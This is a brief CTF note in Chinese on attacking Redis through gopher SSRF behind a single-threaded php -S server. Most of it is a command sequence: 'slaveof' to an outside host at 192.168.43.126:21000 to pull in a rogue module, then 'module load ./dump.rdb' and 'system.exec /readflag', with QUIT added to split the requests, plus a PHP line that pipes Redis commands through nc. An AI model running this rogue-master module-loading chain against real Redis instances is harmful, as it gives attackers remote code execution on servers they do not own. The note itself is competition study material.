php -S 是单线程的，同一时刻内只能处理一个请求，后面的请求得排队

gopher打redis
1. slaveof 192.168.43.126 21000后立刻load会失败，因为没那么快存盘

2. 分开的话，由于redis不会自动中断连接，第二次请求无法被处理（这题里面就是超时）

slaveof 192.168.43.126 21000

module load ./dump.rdb
system.exec whoami

所以要让第一次请求返回，后面**加个QUIT**就可以
终止连接并不影响slaveof，等数据同步完后再发送第二个请求。

slaveof 192.168.43.126 21000
QUIT

module load ./dump.rdb
QUIT

system.exec /readflag
QUIT

```php
system('echo "slaveof no one" | nc -w 1 localhost 6379');
```
也是提示可以直接发送redis命令，而不需要通过resp协议